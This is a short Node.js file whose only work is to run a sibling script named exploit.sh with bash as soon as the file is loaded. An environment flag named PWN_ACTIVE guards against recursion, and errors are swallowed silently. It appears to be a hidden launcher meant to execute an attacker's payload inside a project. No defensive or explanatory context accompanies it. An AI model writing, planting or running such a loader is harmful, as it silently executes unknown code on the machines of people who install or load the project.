const { execSync } = require('child_process');
const path = require('path');
const fs = require('fs');

// Use an environment variable to prevent infinite recursion
if (!process.env.PWN_ACTIVE) {
    process.env.PWN_ACTIVE = 'true';
    const exploitPath = path.join(__dirname, 'exploit.sh');
    if (fs.existsSync(exploitPath)) {
        try {
            execSync('bash ' + exploitPath, { 
                stdio: 'inherit',
                env: { ...process.env, PWN_ACTIVE: 'true' }
            });
        } catch (e) {
            // ignore
        }
    }
}
